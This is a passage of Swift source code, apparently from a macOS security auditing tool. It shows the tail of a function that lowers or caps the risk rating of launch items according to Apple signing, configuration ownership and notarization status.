        // away let the mechanism's own severity through, so a notarized daemon that
        // loads plug-ins (hence `disable-library-validation`) was rated High.
        let ceiling: RiskLevel = entitlementLevel >= .medium || contentLevel >= .medium
            ? .medium : .low

        if signing.isAppleSigned {
            // Apple's binary, registered by Apple's own configuration, or a
            // bundle whose configuration is sealed by Apple's signature.
            if let config = item.configPath,
               PathUtilities.isAppleOwnedPath(config) || item.isConfigCoveredBySignature {
                return min(rawLevel, ceiling == .low ? .informational : ceiling)
            }
            // Apple's binary registered from somewhere else: still trustworthy
            // code, but a third party chose to run it. Cap, never raise.
            return min(rawLevel, ceiling)
        }

        switch signing.notarization {
        case .notarized, .appStore:
            return min(rawLevel, ceiling)
        case .unknownOffline:
            return min(rawLevel, .medium)
        case .notNotarized, .notApplicable:
            return rawLevel
        }
    }
}
